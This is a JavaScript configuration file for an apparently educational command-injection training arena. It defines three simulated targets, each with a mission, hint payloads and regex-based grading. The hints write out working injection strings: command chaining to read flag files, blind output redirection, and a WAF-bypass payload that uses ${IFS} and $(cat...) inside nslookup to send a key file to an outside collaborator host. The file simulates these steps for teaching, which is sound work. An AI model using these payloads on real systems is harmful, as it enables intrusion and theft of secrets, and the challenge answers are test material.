/**
 * Exploit Playground Configuration: OS Command Injection
 * Contains 3 progressive simulated scenarios aligned with Labs 01-05.
 * 100% deterministic, client-side educational state evaluation.
 */

function hasValidShellOperator(rawInput) {
    return /[;&|\n`]|\$\(/.test(String(rawInput || ''));
}

export const arenaScenarios = [
    {
        id: 'ci-target-1',
        stage: 'TARGET 01',
        name: 'CloudPulse Server Monitor',
        domain: 'status.cloudpulse.internal',
        method: 'GET',
        endpointPrefix: '/api/ping?host=',
        defaultInput: '127.0.0.1',
        baseDir: '/usr/bin/ping -c 3 ',
        targetFile: 'FLAG{CLOUDPULSE_ROOT_EXEC_8921}',
        missionText: 'Audit this cloud infrastructure latency checker. The application executes "ping -c 3 [host]". Break out of the ping command using a shell separator and print /opt/flag.txt (reminder: "cat /opt/flag.txt" prints file contents).',
        hintText: 'Use command chaining (e.g., "127.0.0.1 ; cat /opt/flag.txt" or "127.0.0.1 | cat</opt/flag.txt") to run a secondary command after ping.',
        fs: {
            '/opt/flag.txt': 'FLAG{CLOUDPULSE_ROOT_EXEC_8921}',
            '/etc/passwd': 'root:x:0:0:root:/root:/bin/bash\ncloudpulse:x:1001:1001::/home/cloudpulse:/bin/bash'
        },
        evaluate: (rawInput) => {
            const input = String(rawInput || '').trim();
            const hasOperator = hasValidShellOperator(input);

            if (!hasOperator) {
                if (!input || input === '127.0.0.1' || input === 'localhost') {
                    return {
                        blocked: false,
                        canonical: 'normal',
                        output: 'PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.\n64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.035 ms\n64 bytes from 127.0.0.1: icmp_seq=2 ttl=64 time=0.040 ms\n64 bytes from 127.0.0.1: icmp_seq=3 ttl=64 time=0.038 ms\n\n--- 127.0.0.1 ping statistics ---\n3 packets transmitted, 3 received, 0% packet loss'
                    };
                }
                return {
                    blocked: false,
                    canonical: 'no_operator',
                    output: `ping: ${input}: Name or service not known\n(Hint: No shell operator found—the input stayed trapped as the hostname argument!)`
                };
            }

            if (/cat(?:\s+|\${?IFS}?|\s*<\s*)\/opt\/flag\.txt/.test(input)) {
                return {
                    blocked: false,
                    canonical: 'FLAG{CLOUDPULSE_ROOT_EXEC_8921}',
                    output: 'PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.\n64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.031 ms\n\nFLAG{CLOUDPULSE_ROOT_EXEC_8921}'
                };
            }

            if (/\bwhoami\b/.test(input)) {
                return {
                    blocked: false,
                    canonical: 'cloudpulse',
                    output: 'PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.\n\ncloudpulse'
                };
            }

            if (/\bid\b/.test(input)) {
                return {
                    blocked: false,
                    canonical: 'uid=1001(cloudpulse)',
                    output: 'PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.\n\nuid=1001(cloudpulse) gid=1001(cloudpulse) groups=1001(cloudpulse)'
                };
            }

            return {
                blocked: false,
                canonical: 'operator_executed',
                output: 'PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.\n\nCommand executed. Now locate and print /opt/flag.txt!'
            };
        }
    },
    {
        id: 'ci-target-2',
        stage: 'TARGET 02',
        name: 'DocuForge PDF Exporter',
        domain: 'exporter.docuforge.internal',
        method: 'POST',
        endpointPrefix: '/api/generate?title=',
        defaultInput: 'Quarterly_Report',
        baseDir: '/usr/local/bin/wkhtmltopdf',
        targetFile: 'FLAG{DOCUFORGE_BLIND_REDIRECT_3342}',
        missionText: 'DocuForge generates PDFs using a shell helper (stdout discarded). Confirm blind execution first or redirect /secret/flag.txt into the public directory /var/www/static/audit.txt to read the flag.',
        hintText: 'Chain a command with "||" or ";" — e.g. "x || cat /secret/flag.txt > /var/www/static/audit.txt ||" to capture the flag in /static/audit.txt.',
        fs: {
            '/var/www/static/audit.txt': 'FLAG{DOCUFORGE_BLIND_REDIRECT_3342}',
            '/secret/flag.txt': 'FLAG{DOCUFORGE_BLIND_REDIRECT_3342}'
        },
        evaluate: (rawInput) => {
            const input = String(rawInput || '').trim();
            const hasOperator = hasValidShellOperator(input);

            const hasValidRedirect = hasOperator &&
                /cat(?:\s+|\${?IFS}?|\s*<\s*)\/secret\/flag\.txt\s*>{1,2}\s*\/var\/www\/static\/audit\.txt/.test(input);

            if (hasValidRedirect) {
                return {
                    blocked: false,
                    canonical: 'FLAG{DOCUFORGE_BLIND_REDIRECT_3342}',
                    output: 'HTTP/1.1 200 OK\nStatus: PDF Conversion Completed\nSimulated Fetch: GET https://exporter.docuforge.internal/static/audit.txt\n\nFLAG{DOCUFORGE_BLIND_REDIRECT_3342}'
                };
            }

            if (hasOperator && (/\bping\b[^\n]*-c\s*10\b/.test(input) || /\bsleep\s+10\b/.test(input))) {
                return {
                    blocked: false,
                    canonical: 'latency_10s',
                    output: 'HTTP/1.1 200 OK\nResponse Time: 10,042 ms\n\nPDF Generated successfully. (Blind timing side-channel confirmed! Now redirect /secret/flag.txt to /var/www/static/audit.txt.)'
                };
            }

            return {
                blocked: false,
                canonical: 'normal',
                output: 'HTTP/1.1 200 OK\nResponse Time: 44 ms\n\n{\n  "status": "PDF generation queued",\n  "job_id": "pdf-89104"\n}'
            };
        }
    },
    {
        id: 'ci-target-3',
        stage: 'TARGET 03',
        name: 'NetProbe Network Gateway',
        domain: 'telemetry.netprobe-global.io',
        method: 'GET',
        endpointPrefix: '/diagnostics/traceroute?ip=',
        defaultInput: '8.8.8.8',
        baseDir: '/bin/traceroute',
        targetFile: 'FLAG{NETPROBE_OAST_EXFIL_9918}',
        missionText: 'Final Arena Challenge: A WAF (Web Application Firewall) blocks literal spaces (\' \'), tabs, and pipes (\'|\'), while discarding stdout. Tip: In Linux shells, ${IFS} is a built-in variable that expands to a space, and "<" feeds a file into cat without needing spaces. Combine an allowed separator (like ";"), a space bypass, and $(...) command substitution with nslookup to steal /etc/netprobe.key.',
        hintText: 'Use ";" to chain, "${IFS}" for spaces, and "<" to feed the file without spaces: 8.8.8.8;nslookup${IFS}$(cat</etc/netprobe.key).collaborator.net',
        fs: {
            '/etc/netprobe.key': 'FLAG{NETPROBE_OAST_EXFIL_9918}'
        },
        evaluate: (rawInput) => {
            const input = String(rawInput || '');

            // Enforce actual stated WAF restrictions: block spaces, tabs, and pipes
            if (/[ \t|]/.test(input)) {
                return {
                    blocked: true,
                    canonical: 'blocked_waf',
                    reason: 'WAF Policy: Blocked space (\' \'), tab, or pipe (\'|\') character.',
                    output: 'HTTP/1.1 403 Forbidden\nWAF Policy: Blocked space (\' \'), tab, or pipe (\'|\') character.'
                };
            }

            const hasAllowedChainer = /[;&\n]/.test(input);
            const hasOastCmd = /\b(?:nslookup|dig|host|curl)\b/.test(input);
            const hasSubshellKey = /(?:\$\([^)]*netprobe\.key[^)]*\)|`[^`]*netprobe\.key[^`]*`)/.test(input);

            if (hasAllowedChainer && hasOastCmd && hasSubshellKey) {
                return {
                    blocked: false,
                    canonical: 'FLAG{NETPROBE_OAST_EXFIL_9918}',
                    output: 'HTTP/1.1 200 OK\nTraceroute queued.\n\n[Collaborator OAST Monitor]\nCaptured Exfiltrated Subdomain Query:\nFLAG_NETPROBE_OAST_EXFIL_9918.collaborator.net\nDecoded Key: FLAG{NETPROBE_OAST_EXFIL_9918}'
                };
            }

            return {
                blocked: false,
                canonical: 'normal',
                output: 'traceroute to 8.8.8.8 (8.8.8.8), 30 hops max, 60 byte packets\n 1  gateway.netprobe (192.168.1.1)  0.341 ms  0.312 ms\n 2  core1.router (10.0.0.1)  1.205 ms  1.189 ms\n 3  dns.google (8.8.8.8)  8.412 ms  8.390 ms'
            };
        }
    }
];
